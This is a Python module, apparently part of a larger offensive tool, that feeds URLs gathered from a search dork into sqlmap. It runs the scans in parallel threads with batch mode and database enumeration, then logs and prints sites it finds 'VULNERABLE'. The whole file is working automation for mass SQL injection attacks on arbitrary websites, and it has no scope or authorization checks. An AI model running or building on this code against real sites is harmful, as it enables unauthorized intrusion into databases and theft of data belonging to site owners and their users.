import os
import subprocess
from datetime import datetime
from concurrent.futures import ThreadPoolExecutor, as_completed

from .config import DATA_DIR
from .parser import parse_sqlmap_output
from .history import is_url_done, mark_url_done

RESULTS_DIR = os.path.join(DATA_DIR, "results")
RESULTS_TXT = os.path.join(DATA_DIR, "results.txt")

os.makedirs(RESULTS_DIR, exist_ok=True)

def _run_single_sqlmap(url, dork):
    if is_url_done(url):
        return None

    mark_url_done(url)

    ts = datetime.now().strftime("%Y%m%d_%H%M%S_%f")
    safe = url.replace("://", "_").replace("/", "_").replace("?", "_").replace("&", "_")
    base_name = f"{ts}_{safe[:50]}"
    log_path = os.path.join(RESULTS_DIR, f"sql_{base_name}.log")

    cmd = [
        "sqlmap",
        "--batch",
        "--ignore-redirects",
        "--timeout=60",
        "--retries=2",
        "--dbs",
        "-u", url
    ]

    with open(log_path, "w", errors="ignore") as log_file:
        log_file.write(f"[INFO] URL: {url}\n")
        log_file.write(f"[INFO] Dork: {dork}\n")
        log_file.write("=" * 70 + "\n")
        try:
            subprocess.run(cmd, stdout=log_file, stderr=subprocess.STDOUT, text=True)
        except FileNotFoundError:
            log_file.write("\n[ERROR] sqlmap no está instalado o no se encuentra en el PATH.\n")
            return None

    parsed = parse_sqlmap_output(log_path)
    if parsed:
        with open(RESULTS_TXT, "a") as rf:
            rf.write(parsed + "\n")
        return parsed
    return None

def scan_urls_with_sqlmap(urls, dork, max_workers=10):
    print(f"\n[INFO] Iniciando SQLmap para {len(urls)} URLs (máx {max_workers} hilos)...\n")
    results_found = 0

    with ThreadPoolExecutor(max_workers=max_workers) as executor:
        future_to_url = {executor.submit(_run_single_sqlmap, u, dork): u for u in urls}
        for future in as_completed(future_to_url):
            url = future_to_url[future]
            try:
                res = future.result()
                if res:
                    print(f"[VULNERABLE] {url}")
                    print(res)
                    results_found += 1
            except Exception as e:
                print(f"[ERROR] Al procesar {url}: {e}")

    print(f"\n[INFO] Escaneo SQLmap finalizado. URLs vulnerables: {results_found}\n")
